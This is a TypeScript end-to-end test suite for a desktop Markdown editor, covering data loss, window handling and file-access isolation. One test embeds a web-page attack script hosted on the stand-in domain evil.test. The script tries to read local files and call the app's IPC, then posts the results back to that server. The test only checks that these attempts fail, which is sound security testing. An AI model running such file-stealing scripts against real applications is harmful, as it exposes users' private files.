// What must never happen, in the built app: text that is lost, and files that a foreign page reads. Found by a review.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import fs from 'node:fs';
import https from 'node:https';
import path from 'node:path';
import { test } from 'node:test';
import { type App, KEY, Place, sleep, startAgain, until, windowsTitled, xdo } from './driver';
import { command, cursorAfter, fileBase, run, saved, use } from './steps';

/** Titles of all visible windows, native dialogs too. */
function titles(): string[] {
  return windowsTitled('.').map((w) => { try { return xdo('getwindowname', w); } catch { return ''; } });
}
/** The native question about a window that hangs has only the name of the app as its title. */
const nativeQuestion = () => titles().filter((t) => t === 'Dyadox').length;
const front = (title: string) => xdo('windowactivate', '--sync', windowsTitled(title)[0]);
const mark = (app: App) => app.eval(() => { (window as { mark?: number }).mark = 1; });
const isSamePage = (app: App) => app.eval(() => (window as { mark?: number }).mark === 1);

/** Makes flushing documents to the disk slow. */
function slow(t: { after(fn: () => void): void }, ms: number): NodeJS.ProcessEnv {
  const dir = fs.mkdtempSync('/tmp/dyadox-slow-');
  t.after(() => fs.rmSync(dir, { recursive: true }));
  execFileSync('cc', ['-shared', '-fPIC', '-o', path.join(dir, 'slow.so'), path.join(import.meta.dirname, 'slow.c'), '-ldl']);
  return { LD_PRELOAD: path.join(dir, 'slow.so'), DYADOX_SLOW_MS: String(ms) };
}

/** Stands in for the browser: notes what it is asked to open. */
function browser(place: Place) {
  const bin = path.join(place.dir, 'bin'), log = path.join(place.dir, 'opened');
  fs.mkdirSync(bin);
  fs.writeFileSync(path.join(bin, 'xdg-open'), `#!/bin/sh\necho "$1" >> ${log}\n`, { mode: 0o755 });
  return { env: { PATH: `${bin}:${process.env.PATH}` }, opened: () => (fs.existsSync(log) ? fs.readFileSync(log, 'utf8').trim().split('\n') : []) };
}

test('files are read by the app only, with the key in their address', async (t) => {
  await run(t, { 'a.md': '# A\n\n![](x.svg)\n', 'x.svg': '<svg xmlns="http://www.w3.org/2000/svg" width="20" height="20"/>', 'secret.md': 'secret' }, (p) => [p.docs], async (app) => {
    const base = await fileBase(app);
    const answers = await app.eval(async (base: string) => {
      const size = (src: string) => new Promise<number>((r) => { const i = new Image(); i.onload = () => r(i.naturalWidth); i.onerror = () => r(0); i.src = src; });
      const read = (url: string) => fetch(url).then((r) => r.status, () => 0);
      const old = base.replace(/[0-9a-f]{32}\/$/, '');
      return [await read(`${base}secret.md`), await size(`${base}x.svg`), await read(`${old}secret.md`), await size(`${old}x.svg`), await read(`${old}${'0'.repeat(32)}/secret.md`)];
    }, base);
    assert.deepEqual(answers.slice(0, 2), [200, 20]);
    assert.ok(answers.slice(2).every((a) => a === 0 || a === 403), answers.join());
  });
});

// Needs a server the web view trusts: DYADOX_TEST_TLS is a folder with key.pem and cert.pem for evil.test, whose authority
// the system knows, and evil.test has to be this computer. Without that the rules are tested in src-tauri/src/protocol.rs.
test('a web panel reads nothing of the folder', { skip: !process.env.DYADOX_TEST_TLS && 'no DYADOX_TEST_TLS' }, async (t) => {
  const got: string[] = [];
  const names = ['secret.md', 'data.json', 'x.svg', 'v.viz', 'a/layout.json'];
  const attack = (known: string) => `(async()=>{const out=[];for(const b of ${known})for(const p of ${JSON.stringify(names)}){try{const r=await fetch(b+p);out.push('READ '+p+' '+r.status+' '+await r.text())}catch(e){out.push('no')}
    out.push(await new Promise(r=>{const i=new Image();i.onload=()=>r('SEEN '+p);i.onerror=()=>r('no');i.src=b+p}))}
    try{const r=await fetch('ipc://localhost/list_files',{method:'POST',body:'{}'});out.push('IPC '+r.status)}catch(e){out.push('no')}return out.join(';')})()`;
  let base = '';
  const page = () => {
    const known = JSON.stringify(['dyadox-file://localhost/', `dyadox-file://localhost/${'0'.repeat(32)}/`]);
    // The second round knows the key, as if it had leaked: a script still reads nothing
    const withKey = JSON.stringify([base]);
    const inner = (list: string) => attack(list).replace(/'SEEN '/g, list === withKey ? `'pixels '` : `'SEEN '`);
    return `<!doctype html><script>const send=(w,t)=>fetch('/log',{method:'POST',body:w+' '+origin+' '+t});
      for (const run of [()=>${inner(known)},()=>${inner(withKey)}]) run().then(t=>send('direct',t));
      addEventListener('message',e=>send('sandboxed',e.data));
      const f=document.createElement('iframe');f.sandbox='allow-scripts';f.srcdoc=${JSON.stringify(`<script>for (const run of [()=>${inner(known)},()=>${inner(withKey)}]) run().then(t=>parent.postMessage(t,'*'))</script>`).replaceAll('</script>', '<\\/script>')};document.documentElement.append(f)</script>`;
  };
  const tls = process.env.DYADOX_TEST_TLS!;
  const server = https.createServer({ key: fs.readFileSync(path.join(tls, 'key.pem')), cert: fs.readFileSync(path.join(tls, 'cert.pem')) }, (q, r) => {
    let body = '';
    q.on('data', (d) => { body += d; });
    q.on('end', () => { if (q.url === '/log') got.push(body); r.setHeader('content-type', 'text/html'); r.end(q.url === '/' ? page() : ''); });
  }).listen(8443);
  t.after(() => server.close());
  const files = { 'a.md': '# A\n\n![](x.svg)\n\n![](v.viz)\n\ntext\n', 'secret.md': 'secret', 'data.json': '{}', 'x.svg': '<svg xmlns="http://www.w3.org/2000/svg" width="20" height="20"/>', 'v.viz': '<flow>\n  A -> B\n</flow>\n', 'a/layout.json': '{}' };
  for (const single of [false, true]) {
    got.length = 0;
    await run(t, files, (p) => [single ? p.path('a.md') : p.docs], async (app, place) => {
      base = await fileBase(app);
      await app.eval(() => { location.hash = '#/a.md'; });
      place.write('a.md', files['a.md'] + '\n<web-panel src="https://evil.test:8443/"></web-panel>\n');
      await sleep(1500);
      if (!got.length && await app.has('.sd-panel button, .web-panel button')) await (await app.find('.sd-panel button, .web-panel button')).click();
      await until('four reports', () => got.length >= 4);
      for (const line of got) assert.doesNotMatch(line, /READ|SEEN|IPC 200/, line);
      assert.ok(got.some((l) => l.startsWith('sandboxed')) && got.some((l) => l.startsWith('direct https://evil.test')), got.join('\n'));
    });
  }
});

test('links in an SVG open in the browser, and the window cannot be led away', async (t) => {
  const link = (attr: string, x: string) => `<svg width="200" height="40"><a ${attr}="https://example.com/${x}"><rect class="${x}" width="200" height="40" fill="teal"/></a></svg>`;
  const place = new Place({ 'a.md': `# A\n\ntext\n\n${link('href', 'one')}\n\n${link('xlink:href', 'two')}\n\n<svg width="200" height="40"><a href="Other.md"><rect class="three" width="200" height="40" fill="red"/></a></svg>\n\nend\n`, 'Other.md': '# Other\n' });
  t.after(() => place.remove());
  const { env, opened } = browser(place);
  await use(t, place, [place.path('a.md')], async (app) => {
    await app.see('end');
    await mark(app);
    for (const n of ['one', 'two']) {
      await (await app.find(`rect.${n}`)).click();
      await until(n, () => opened().includes(`https://example.com/${n}`));
    }
    await (await app.find('rect.three')).click();
    await sleep(1000);
    assert.ok(await isSamePage(app));
    // Whatever the interface misses, Rust refuses, before anything of the page is lost
    for (const to of ['https://example.com/', 'tauri://localhost/Other.md', 'data:text/html,x', 'about:blank', 'BLOB', `${await fileBase(app)}a.md`]) {
      await app.eval((to: string) => { setTimeout(() => { location.href = to === 'BLOB' ? URL.createObjectURL(new Blob(['x'], { type: 'text/html' })) : to; }, 0); }, to);
      await sleep(700);
      assert.ok(await isSamePage(app), to);
      assert.match(await app.eval(() => location.href), /^tauri:\/\/localhost\/(index\.html)?#/, to);
    }
    await cursorAfter(app, 'text');
    await app.type(' still here');
    await saved(place, 'a.md', 'still here');
    assert.equal(opened().length, 2);
  }, env);
});

test('reloading does not throw text away', async (t) => {
  await run(t, { 'a.md': '# A\n\ntext\n' }, ['a.md'], async (app, place) => {
    await cursorAfter(app, 'text');
    await mark(app);
    // Its text cannot be saved
    fs.chmodSync(place.path('a.md'), 0o444);
    await app.type(' MINE');
    await sleep(900);
    front('a.md');
    for (const key of ['F5', 'ctrl+F5', 'ctrl+r', 'ctrl+shift+r']) { xdo('key', key); await sleep(300); }
    assert.ok(await isSamePage(app));
    // The native menu: not where it had only "Reload", there where text is
    const right = async (selector: string) => {
      const before = windowsTitled('').length;
      const b = await (await app.find(selector)).box();
      const [x, y] = await app.eval(() => [window.outerWidth - window.innerWidth, window.outerHeight - window.innerHeight]);
      xdo('mousemove', '--window', windowsTitled('a.md')[0], String(Math.round(b.x + 8 + x)), String(Math.round(b.y + 8 + y)), 'click', '3');
      await sleep(600);
      await app.shot(`menu-${selector.replace(/\W+/g, '')}`);
      return windowsTitled('').length - before;
    };
    assert.equal(await right('.crumbs'), 0);
    assert.ok(await right('.cm-line') > 0);
    xdo('key', 'Escape');
    await sleep(300);
    // Any other way asks first. WebDriver answers that question by itself, so here only whether there is one.
    const asks = () => app.eval(() => { const e = new Event('beforeunload', { cancelable: true }); window.dispatchEvent(e); return e.defaultPrevented; });
    assert.equal(await asks(), true);
    fs.chmodSync(place.path('a.md'), 0o644);
    await cursorAfter(app, 'MINE');
    await app.type('!');
    await saved(place, 'a.md', 'MINE!');
    await until('nothing to ask', async () => !(await asks()));
  });
});

test('copy and paste stay in the native menu', async (t) => {
  await run(t, { 'a.md': '# A\n\ntext\n' }, ['a.md'], async (app, place) => {
    execFileSync('sh', ['-c', 'printf pasted | timeout 20 xclip -selection clipboard -i >/dev/null 2>&1 &']);
    await cursorAfter(app, 'text');
    front('a.md');
    const b = await (await app.find('.cm-line', 'text')).box();
    const y = await app.eval(() => window.outerHeight - window.innerHeight);
    xdo('mousemove', '--window', windowsTitled('a.md')[0], String(Math.round(b.x + 60)), String(Math.round(b.y + b.height / 2 + y)), 'click', '3');
    await sleep(600);
    // Cut and Copy are off without a selection, so the first entry the arrow reaches is Paste
    xdo('key', 'Down', 'Return');
    await saved(place, 'a.md', 'pasted');
  });
});

test('kept open, a window is not called unresponsive', async (t) => {
  await run(t, { 'a.md': '# A\n\ntext\n' }, ['a.md'], async (app, place) => {
    await cursorAfter(app, 'text');
    fs.chmodSync(place.path('a.md'), 0o444);
    await app.type(' x');
    await sleep(900);
    front('a.md');
    xdo('key', 'ctrl+w');
    await app.find('dialog.question');
    xdo('key', 'Return');
    await until('the question is gone', async () => !(await app.has('dialog.question')));
    // And a second attempt while the first question is open
    await sleep(3000);
    xdo('key', 'ctrl+w');
    await app.find('dialog.question');
    await sleep(500);
    xdo('key', 'ctrl+w');
    await sleep(9500);
    assert.equal(nativeQuestion(), 0, titles().join('; '));
    assert.ok(await app.has('dialog.question'));
  });
});

test('quitting with several windows asks in each and nowhere else', async (t) => {
  await run(t, { 'a.md': '# A\n\ntext\n', 'b.md': '# B\n\ntext\n', 'c.md': '# C\n' }, ['a.md', 'b.md', 'c.md'], async (app, place) => {
    await until('three windows', () => ['a.md', 'b.md', 'c.md'].every((n) => windowsTitled(n).length === 1));
    const handles: string[] = await until('both pages', async () => {
      const out: string[] = [];
      for (const h of await app.handles()) { await app.switchTo(h); if (await app.has('.cm-line', 'text')) out.push(h); }
      return out.length === 2 ? out : null;
    });
    for (const n of ['a.md', 'b.md']) fs.chmodSync(place.path(n), 0o444);
    for (const h of handles) { await app.switchTo(h); await cursorAfter(app, 'text'); await app.type(' x'); }
    await sleep(900);
    xdo('key', 'ctrl+q');
    await until('c.md is closed', () => windowsTitled('c.md').length === 0);
    await sleep(9500);
    assert.equal(nativeQuestion(), 0, titles().join('; '));
    for (const h of handles) { await app.switchTo(h); assert.ok(await app.has('dialog.question')); }
    // One is kept, the other one closed: only the kept one is noted for the next start
    await app.switchTo(handles[0]);
    const kept = (await app.eval(() => location.hash)).slice(2);
    await (await app.find('dialog button', 'Keep open')).click();
    await app.switchTo(handles[1]);
    await (await app.find('dialog button', 'Close without saving')).click();
    await until('one window', () => windowsTitled('\\.md').length === 1);
    await until('the list of windows', () => place.app().windows.map((w) => path.basename(w.path)).join() === kept);
  });
});

test('the same file started several times at once is one window', async (t) => {
  const names = ['b.md', 'c.md', 'd.md', 'e.md', 'f.md', 'g.md'];
  await run(t, Object.fromEntries(['a.md', ...names].map((n) => [n, `# ${n}\n\ntext\n`])), ['a.md'], async (app, place) => {
    for (const n of names) {
      await Promise.all([1, 2, 3].map(() => startAgain(place, [place.path(n)])));
      await until(n, () => windowsTitled(n).length > 0);
      await sleep(900);
      assert.equal(windowsTitled(n).length, 1, titles().join('; '));
      assert.equal(place.app().windows.filter((w) => path.basename(w.path) === n).length, 1);
    }
    assert.equal(nativeQuestion(), 0);
    assert.equal((await app.handles()).length, names.length + 1);
  });
});

test('a full disk is said, and the file stays as it was', { skip: !process.env.DYADOX_SMALL_DISK && 'no DYADOX_SMALL_DISK' }, async (t) => {
  const dir = fs.mkdtempSync(path.join(process.env.DYADOX_SMALL_DISK!, 'ui-'));
  t.after(() => fs.rmSync(dir, { recursive: true }));
  const file = path.join(dir, 'a.md');
  fs.writeFileSync(file, '# A\n\ntext\n');
  await run(t, {}, () => [file], async (app) => {
    await app.see('text');
    const { ino } = fs.statSync(file);
    execFileSync('sh', ['-c', `dd if=/dev/zero of=${dir}/fill bs=4k 2>/dev/null || true`]);
    await cursorAfter(app, 'text');
    await app.type(' more');
    await app.see('the disk is full');
    await app.shot('disk-full');
    assert.deepEqual([fs.readFileSync(file, 'utf8'), fs.statSync(file).ino, fs.readdirSync(dir)], ['# A\n\ntext\n', ino, ['a.md', 'fill']]);
    front('a.md');
    xdo('key', 'ctrl+w');
    await app.find('dialog.question', 'disk is full');
    await app.keys(KEY.escape);
    await until('the question is gone', async () => !(await app.has('dialog.question')));
    fs.rmSync(path.join(dir, 'fill'));
    await cursorAfter(app, 'more');
    await app.type('!');
    await until('saved', () => fs.readFileSync(file, 'utf8') === '# A\n\ntext more!\n');
  });
});

test('closing waits for a save that is under way', async (t) => {
  await run(t, { 'a.md': '# A\n\ntext\n' }, ['a.md'], async (app, place) => {
    await cursorAfter(app, 'text');
    await app.type(' MINE');
    await sleep(500); // the save has begun
    front('a.md');
    xdo('key', 'ctrl+w');
    await until('closed', () => windowsTitled('a.md').length === 0);
    assert.equal(place.read('a.md'), '# A\n\ntext MINE\n');
    assert.deepEqual(fs.readdirSync(place.docs), ['a.md']);
  }, slow(t, 1200));
});

test('a save that takes very long asks in the window, not natively', async (t) => {
  await run(t, { 'a.md': '# A\n\ntext\n' }, ['a.md'], async (app, place) => {
    await cursorAfter(app, 'text');
    await app.type(' MINE');
    front('a.md');
    xdo('key', 'ctrl+w');
    await until('the question', () => app.has('dialog.question', 'unusually long'), 11_000);
    await sleep(1500);
    assert.equal(nativeQuestion(), 0, titles().join('; '));
    xdo('key', 'Return');
    await saved(place, 'a.md', 'MINE');
    assert.equal(windowsTitled('a.md').length, 1);
  }, slow(t, 12_000));
});

test('a page that hangs still gets the native question', async (t) => {
  await run(t, { 'a.md': '# A\n\ntext\n' }, ['a.md'], async (app) => {
    await app.see('text');
    await app.eval(() => { setTimeout(() => { const end = Date.now() + 14_000; while (Date.now() < end); }, 50); });
    await sleep(300);
    front('a.md');
    xdo('key', 'ctrl+w');
    await until('the native question', () => nativeQuestion() === 1, 12_000);
    await sleep(6000);
  });
});

test('a rename with a page that can only be read asks, and says which', async (t) => {
  const mixed = '# M\r\n\n[alpha](Alpha.md)\n';
  await run(t, { 'Alpha.md': '# Alpha\n\ntext\n', 'mixed.md': mixed, 'fine.md': '# F\n\n[alpha](Alpha.md)\n' }, (p) => [p.docs], async (app, place) => {
    const rename = async (to: string) => {
      await (await app.find('.side [role="treeitem"]', 'Alpha')).click();
      await app.keys(KEY.f2);
      await (await app.find('.side input, [role="dialog"] input')).click();
      await app.keys(KEY.ctrl, 'a');
      await app.type(to);
      await app.keys(KEY.enter);
      await app.find('dialog.question', 'mixed.md');
    };
    await app.eval(() => { location.hash = '#/Alpha.md'; });
    await app.see('text');
    await rename('newname');
    await app.shot('locked-links');
    xdo('key', 'Return');
    await app.see('Nothing was renamed');
    await sleep(200);
    assert.deepEqual(fs.readdirSync(place.docs).sort(), ['Alpha.md', 'fine.md', 'mixed.md']);
    await app.keys(KEY.escape);
    await until('the dialogs are gone', async () => !(await app.has('[role="dialog"], dialog')));
    await sleep(300);
    await rename('newname');
    await (await app.find('dialog button', 'Go on without')).click();
    await saved(place, 'fine.md', 'newname.md');
    assert.deepEqual(fs.readdirSync(place.docs).sort(), ['fine.md', 'mixed.md', 'newname.md']);
    assert.equal(place.read('mixed.md'), mixed);
    await app.see('Links not adjusted in: mixed.md');
    // The editor shows what is on the disk, not the text it would have written
    await app.eval(() => { location.hash = '#/mixed.md'; });
    await app.see('line endings');
    assert.ok(!(await app.eval(() => document.querySelector('.cm-content')?.textContent ?? '')).includes('newname'));
  });
});

test('"Open the folder of this file" asks if something is not saved', async (t) => {
  await run(t, { 'a.md': '# A\n\ntext\n', 'b.md': '# B\n' }, ['a.md'], async (app, place) => {
    await cursorAfter(app, 'text');
    fs.chmodSync(place.path('a.md'), 0o444);
    await app.type(' MINE');
    await sleep(900);
    await command(app, 'Open the folder of this file');
    await app.find('dialog.question', 'write-protected');
    await app.shot('parent-unsaved');
    xdo('key', 'Return');
    await sleep(500);
    assert.equal(await app.has('.side'), false);
    assert.match(await app.text(), /MINE/);
    await command(app, 'Open the folder of this file');
    await (await app.find('dialog button', 'Open without saving')).click();
    await app.find('.side [role="treeitem"]', 'B');
  });
});

test('names that are not UTF-8 open or are explained, also in a second start', async (t) => {
  const place = new Place({ 'a.md': '# A\n' });
  t.after(() => place.remove());
  // Node cannot write such names, a shell can
  const sh = (script: string) => execFileSync('sh', ['-c', script], { cwd: place.docs, env: place.env(), encoding: 'utf8' });
  sh('d="caf$(printf \'\\351\')"; mkdir "$d"; printf "# Inside\\n\\ntext\\n" > "$d/in.md"; echo x > "$d.md"');
  await use(t, place, [place.path('a.md')], async (app) => {
    await app.see('A');
    const { DYADOX_DESKTOP_BINARY: given, CARGO_TARGET_DIR: target } = process.env;
    const program = given ?? `${target}/release/dyadox-desktop`;
    sh(`${program} caf*/ 2>&1`);
    await until('the folder', () => windowsTitled('caf').length === 1);
    sh(`${program} caf*/in.md 2>&1`);
    await until('the file in it', () => windowsTitled('in.md').length === 1);
    await sleep(800);
    front('in.md');
    xdo('key', 'ctrl+End');
    xdo('type', '--delay', '30', 'typed');
    await until('saved', () => sh('cat caf*/in.md').includes('typed'));
    sh(`${program} caf*.md 2>&1`);
    await until('the explanation', () => nativeQuestion() === 1);
    await app.shot('not-utf8');
  });
});
